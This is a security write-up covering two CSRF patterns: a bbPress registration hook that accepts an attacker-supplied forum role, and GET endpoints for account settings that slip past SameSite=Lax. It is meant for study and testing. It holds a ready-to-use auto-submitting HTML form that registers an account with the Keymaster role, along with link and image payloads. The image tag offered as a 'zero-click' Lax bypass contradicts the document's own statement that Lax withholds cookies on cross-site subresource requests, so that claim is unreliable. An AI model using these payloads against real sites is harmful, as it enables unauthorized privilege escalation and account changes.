# CSRF Logic Flaws: Plugin Hook Privilege Escalation and GET-Based State Change

Two distinct CSRF patterns: WordPress plugin (bbPress) that processed attacker-controlled POST parameters during user registration because plugin hook designed for profile edits fired during registration; and GET-based state-changing endpoint bypassing SameSite=Lax.

---

## Case 1: WordPress Plugin Hook Registration-Time Privilege Escalation (bbPress Pattern)

### Indicators

- WordPress plugin hooks into `profile_update`, `user_register`, or `wp_insert_user`
- Hook processes POST parameters related to roles or permissions
- Registration form at `wp-login.php?action=register` is public-facing and intentionally lacks WordPress nonces
- Role-setting parameter (e.g., `bbp-forums-role`, `role`, `group_id`, `is_admin`) consumed by hook without its own nonce validation

### Exploitation

BbPress plugin assigned forum roles via `bbp_profile_update_role()` function intended to run only during profile edits. WordPress's `profile_update` hook also fires during new user registration. Since registration endpoint has no nonce by design, bbPress's role assignment ran with attacker-controlled POST data.

Secondary bypass: `bbp_validate_registration_role()` blocked Keymaster assignment during registration, but `bbp_profile_update_role()` executed second time afterward and overrode that restriction.

### Exploit PoC

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Loading...</title>
</head>
<body onload="document.getElementById('csrf-form').submit();">
  <form id="csrf-form" action="http://target.example.com/wp-login.php" method="POST">
    <input type="hidden" name="user_login" value="evilpen">
    <input type="hidden" name="user_email" value="attacker@email.com">
    <input type="hidden" name="action" value="register">
    <input type="hidden" name="bbp-forums-role" value="bbp_keymaster">
  </form>
</body>
</html>
```

### Key Takeaways

- **Audit plugin hooks on registration flows** — plugins hooking into `profile_update`, `user_register`, or `wp_insert_user` may process attacker-controlled POST parameters without their own nonce checks
- **Test for extra POST parameter injection on registration** — add role/privilege parameters (`role`, `user_role`, `bbp-forums-role`, `group_id`, `is_admin`) to registration requests
- **Registration endpoints deliberately lack CSRF tokens** — any plugin logic triggered during registration inherits that lack of protection
- bbPress 2.6.12 patched this by explicitly preventing `bbp_profile_update_role()` from executing during new user registration

---

## Case 2: GET-Based CSRF on Account Settings (SameSite=Lax Bypass)

### Indicators

- Account settings or preference endpoint accepts GET requests with query parameters triggering state changes
- No CSRF token, no custom header, no Referer/Origin validation
- Session cookies use `SameSite=Lax` (explicitly or by browser default)

### Exploitation

`SameSite=Lax` prevents cookies from being sent on subresource requests originating cross-site, but **does not block cookies on top-level GET navigations**.

```html
<html>
<body>
  <a href="https://target.example.com/account/settings?param=value">click</a>
</body>
</html>
```

Zero-click variant:
```html
<img src="https://target.example.com/account/settings?param=value">
```

### Key Takeaways

- **Settings endpoints using GET for state changes are inherently CSRF-vulnerable** — `SameSite=Lax` does not protect GET requests on top-level navigations
- **Even "low-impact" settings changes are valid findings** — network routing, notification preferences, privacy settings all represent unauthorized state modification
- Fix: require POST (with CSRF token) for all state-changing operations including preference toggles
